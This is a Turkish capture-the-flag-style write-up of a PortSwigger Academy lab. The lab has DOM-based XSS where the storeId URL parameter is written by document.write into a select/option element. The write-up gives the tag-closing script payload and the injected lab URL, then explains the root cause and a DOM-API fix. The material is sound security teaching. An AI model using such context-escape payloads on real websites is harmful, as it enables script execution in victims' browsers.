---
title: "DOM XSS in document.write sink using source location.search inside a select element"
short_title: "DOM XSS · document.write select"
slug: dom-xss-document-write-select
order: 9
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element"
category: "Cross-Site Scripting"
difficulty: "Practitioner"
tags: [xss, dom-xss, document-write, context-escape, owasp-a03]
description: "Stok kontrol formundaki mağaza seçimi, URL'den gelen storeId değerini document.write ile bir select/option yapısına filtresiz yazıyor; etiket bağlamından çıkılarak script enjekte edilebiliyor."
tldr:
  vuln: "`storeId` parametresinde DOM-based XSS (`document.write` sink, `<select>/<option>` bağlamı)"
  impact: "Kurbanın tarayıcısında keyfi JavaScript çalıştırma"
  root_cause: "Kullanıcı girdisi kodlama yapılmadan `document.write` ile `<option>` etiketi içine yazılıyor"
  fix: "DOM API'leri (`createElement`, `textContent`) kullanmak; `document.write` terk etmek"
---

## Senaryo

E-ticaret uygulamasının ürün sayfasında bir stok kontrol formu bulunuyor. Form, mağaza seçeneklerini `<select>` elementi içinde gösteriyor. JavaScript kodu, URL'deki `storeId` parametresinden gelen değeri `document.write` ile bu seçim listesine yazıyor. Hedef, `<select>` bağlamından çıkıp `alert` fonksiyonunu çağıran bir DOM XSS saldırısı gerçekleştirmek.

## Keşif

Bir ürün sayfası açıldığında stok kontrol formunu oluşturan JavaScript:

```javascript
var stores = ["London","Paris","Milan"];
var store = (new URLSearchParams(window.location.search)).get('storeId');
document.write('<select name="storeId">');
if(store) {
    document.write('<option selected>'+store+'</option>');
}
for(var i=0;i<stores.length;i++) {
    if(stores[i] === store) {
        continue;
    }
    document.write('<option>'+stores[i]+'</option>');
}
document.write('</select>');
```

URL'de varsayılan olarak `storeId` parametresi bulunmuyor. Ancak saldırgan bu parametreyi URL'e ekleyerek kodu tetikleyebilir.

## Analiz

Kod akışı:

1. URL'den `storeId` parametresi okunuyor (**source**: `location.search`).
2. Parametre varsa değeri `document.write` ile `<option>` etiketi içine yazılıyor (**sink**: `document.write`).
3. Ardından sabit mağaza listesi ekleniyor.

`?storeId=Istanbul` eklendiğinde oluşan HTML:

```html
<select name="storeId">
    <option selected>Istanbul</option>
    <option>London</option>
    <option>Paris</option>
    <option>Milan</option>
</select>
```

Önceki `document.write` lab'ından farkı **bağlam**: orada girdi bir `<img>` etiketinin `src` özniteliğindeydi (`"` ve `>` ile çıkılıyordu); burada girdi `<option>` ve `<select>` etiketlerinin **içeriğinde**. Bu bağlamdan çıkmak için her iki etiketi de kapatmak gerekiyor.

Ayrıca `storeId` parametresi varsayılan URL'de yok. Bu, saldırganın parametreyi **kendisinin eklediği** bir senaryo; geliştirici muhtemelen bu parametrenin yalnızca kendi uygulaması tarafından üretileceğini varsaymış.

## İstismar

`<option>` ve `<select>` etiketlerini kapatıp kendi `<script>` etiketini enjekte etmek yeterli:

```text
</option></select><script>alert(1)</script>
```

Ürün sayfasının URL'ine eklenir:

```text
https://<lab-id>.web-security-academy.net/product?productId=3&storeId=</option></select><script>alert(1)</script>
```

`document.write` şunu yazar:

```html
<select name="storeId">
    <option selected></option></select><script>alert(1)</script></option>
    <option>London</option>
    ...
</select>
```

Tarayıcı bunu ayrıştırırken:

1. `<option selected>` — açılır, hemen `</option>` ile kapanır.
2. `</select>` — seçim listesi kapanır. Artık `<select>` bağlamının dışındayız.
3. `<script>alert(1)</script>` — `document.write` ile yazıldığı için tarayıcı tarafından çalıştırılır.
4. Kalan `</option>`, `<option>` ve `</select>` etiketleri anlamsız kalır ama sayfayı bozmaz.

> **İPUCU** Bağlam kaçışında hangi etiketlerin kapatılması gerektiğini Elements panelinden görmek en kolay yoldur. Zararsız bir değer (örn. `test123`) verip DOM'daki konumunu inceleyerek kaç katman etiket kapatmanız gerektiğini belirleyebilirsiniz.
{: .tip }

## Kök neden

Kullanıcı girdisi HTML bağlamına kodlama yapılmadan yazılıyor:

```javascript
document.write('<option selected>'+store+'</option>');
```

`store` değişkeninde `<`, `>` ve `/` gibi HTML yapısal karakterleri veri olarak değil etiket olarak yorumlanıyor.

## Düzeltme

Seçim listesi DOM API'leri ile oluşturulmalı:

```javascript
var select = document.createElement('select');
select.name = 'storeId';

if (store) {
    var opt = document.createElement('option');
    opt.textContent = store;
    opt.selected = true;
    select.appendChild(opt);
}

stores.forEach(function(s) {
    if (s !== store) {
        var opt = document.createElement('option');
        opt.textContent = s;
        select.appendChild(opt);
    }
});

document.getElementById('stockCheckForm').appendChild(select);
```

`textContent` kullanıldığında `</option></select><script>...` düz metin olarak görüntülenir ve HTML olarak ayrıştırılmaz.

Ek savunma:

- `storeId` parametresi sunucu tarafında bilinen mağaza listesiyle karşılaştırılabilir (allowlist).
- `document.write` kullanımı tamamen terk edilmeli.

## Çıkarımlar

- DOM XSS'te bağlam kaçışı, reflected XSS'tekiyle aynı mantığı izler: girdinin düştüğü yeri anla, orayı kapat, kendi kodunu yaz.
- URL'de varsayılan olarak bulunmayan bir parametre de saldırı vektörü olabilir; JavaScript kodunun o parametreyi okuyor olması yeterli.
- İç içe etiket bağlamlarında (`<select><option>`) birden fazla kapanış etiketi gerekir; bağlam derinliği arttıkça payload da uzar.
